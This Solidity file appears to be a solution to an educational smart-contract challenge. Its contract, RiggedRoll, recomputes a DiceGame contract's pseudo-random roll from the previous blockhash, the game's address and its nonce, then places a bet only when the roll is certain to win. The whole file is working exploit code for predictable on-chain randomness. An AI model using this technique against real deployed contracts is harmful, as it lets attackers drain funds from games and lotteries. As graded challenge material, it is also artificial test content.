pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    error RiggedRoll_LostRoll();
    error RiggedRoll_NotEnoughBalance();

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address _to, uint256 _amount) external onlyOwner {
        (bool sent, ) = payable(_to).call{value: _amount}("");
        require(sent, "ETH transfer failed");
    }

    // Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
    function riggedRoll() external {
        if (address(this).balance < 0.002 ether) {
            revert RiggedRoll_NotEnoughBalance();
        }

        uint256 nonce = diceGame.nonce();
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), nonce));
        uint256 roll = uint256(hash) % 16;

        console.log("Rigged predicted roll:", roll);

        // Only roll if guaranteed to win
        if (roll > 5) {
            revert RiggedRoll_LostRoll();
        }

        diceGame.rollTheDice{value: 0.002 ether}();
    }

    // Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable {}
}
